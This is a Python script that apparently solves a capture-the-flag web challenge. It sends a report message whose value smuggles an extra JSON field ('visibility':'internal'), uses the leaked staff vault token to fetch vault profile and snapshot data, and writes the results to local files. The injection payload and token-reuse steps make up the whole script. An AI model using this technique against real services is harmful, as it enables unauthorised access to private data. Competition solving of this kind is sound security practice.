import json, urllib.request, urllib.error
BASE="http://34.14.161.157:8082"
import os
TOK=os.environ.get("TEAM_TOKEN","")
def req(path, method="GET", body=None, headers=None):
    h={"X-Team-Token":TOK}
    if headers: h.update(headers)
    data=None
    if body is not None:
        data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=h)
    try:
        with urllib.request.urlopen(r,timeout=15) as resp: return resp.status, dict(resp.headers), resp.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read().decode("utf-8","replace")

s,h,b=req("/api/report","POST",{"message":'x", "visibility":"internal'})
print(s, b[:600])
j=json.loads(b)
vault=j.get("staff",{}).get("vault")
print("VAULT:", vault)
if vault:
    s,h,b=req("/api/vault/me",headers={"X-Vault":vault})
    print("ME", s, b[:1000])
    s,h,b=req("/api/vault/snapshot",headers={"X-Vault":vault})
    print("SNAP", s, "len", len(b), b[:800])
    open(r"C:\Users\stali\OneDrive\Desktop\Shaastra CTF\challenges\404\snapshot.json","w",encoding="utf-8").write(b)
    open(r"C:\Users\stali\OneDrive\Desktop\Shaastra CTF\challenges\404\me.json","w",encoding="utf-8").write(req("/api/vault/me",headers={"X-Vault":vault})[2])
